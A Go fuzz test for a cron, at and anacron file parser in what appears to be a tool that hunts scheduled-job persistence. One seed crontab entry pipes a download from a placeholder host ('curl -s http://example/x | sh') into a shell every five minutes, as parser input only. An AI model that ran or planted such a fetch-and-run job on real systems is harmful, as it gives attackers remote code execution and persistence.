package cron

import (
	"path"
	"slices"
	"strings"
	"testing"

	"github.com/Get-Sybers/gopinfo/record"

	"github.com/Get-Sybers/godaemonhunter/internal/parsertest"
)

// FuzzParseByFamily: whatever the path and the text, each line that is neither
// blank nor a comment gives one record, and the record holds the line word for
// word. A crontab in the spool belongs to the user it is named after.
func FuzzParseByFamily(f *testing.F) {
	f.Add("etc/crontab", "# m h dom mon dow user command\nSHELL=/bin/sh\n17 *\t* * *\troot    cd / && run-parts /etc/cron.hourly\r\n"+
		"@reboot root /opt/x.sh\n@daily alone\n*/5 1-3,7 * jan mon\n")
	f.Add("var/spool/cron/crontabs/Alice", "*/5 * * * * curl -s http://example/x | sh\nMAILTO = \"\"\n@hourly  ls  -la\n")
	f.Add("private/var/at/tabs/bob", "@monthly x\n")
	f.Add("etc/anacrontab", "RANDOM_DELAY=45\n7\t25\tcron.weekly\trun-parts /etc/cron.weekly\n@monthly 45 cron.monthly\n")
	f.Add("private/etc/periodic.conf", "daily_output=\"/var/log/daily.out\"\n. /etc/periodic.conf.local\n")
	f.Add("var/spool/at/a00001019ff488", "#!/bin/sh\n# atrun uid=1000 gid=1000\numask 22\n/tmp/job.sh\n")
	f.Add("etc/cron.daily/logrotate", "#!/bin/sh\n")

	f.Fuzz(func(t *testing.T, rel, text string) {
		if len(text) > parsertest.MaxText || len(path.Base(rel)) > 255 {
			return
		}
		fam, owner := family(rel)
		if owner != "" && owner != path.Base(rel) {
			t.Fatalf("%q belongs to %q", rel, owner)
		}
		if fam == "" {
			fam = "system"
		}
		recs, err := parsertest.Records[cronRecord](t, 1024*(len(text)+2), func(w *record.Writer) (int, error) {
			return parseByFamily(strings.NewReader(text), fam, owner, path.Base(rel), rel, w)
		})
		if err != nil {
			t.Fatal(err)
		}
		if fam == "at" || fam == "runparts" {
			if len(recs) != 1 || fam == "at" && recs[0].Script != parsertest.Text(text) {
				t.Fatalf("%+v", recs)
			}
			return
		}
		for i, line := range strings.Split(parsertest.Text(text), "\n") {
			want := strings.Fields(line)
			if len(want) == 0 || strings.HasPrefix(want[0], "#") {
				continue
			}
			if len(recs) == 0 || recs[0].Line != i+1 {
				t.Fatalf("no record for line %d, %q: %+v", i+1, line, recs)
			}
			rec := recs[0]
			recs = recs[1:]
			got := strings.Fields(strings.Join([]string{rec.Schedule, rec.Period, rec.Delay, rec.JobID, rec.User, rec.Command, rec.Raw}, " "))
			if rec.RecordType == "crontab_env" { // the blanks around "=" are not part of it
				got = []string{strings.Join(strings.Fields(rec.Name+"="+rec.Value), "")}
				want = []string{strings.Join(want, "")}
			}
			if !slices.Equal(got, want) {
				t.Fatalf("%q from the line %q", got, line)
			}
		}
		if len(recs) > 0 {
			t.Fatalf("%d records too many: %+v", len(recs), recs[0])
		}
	})
}
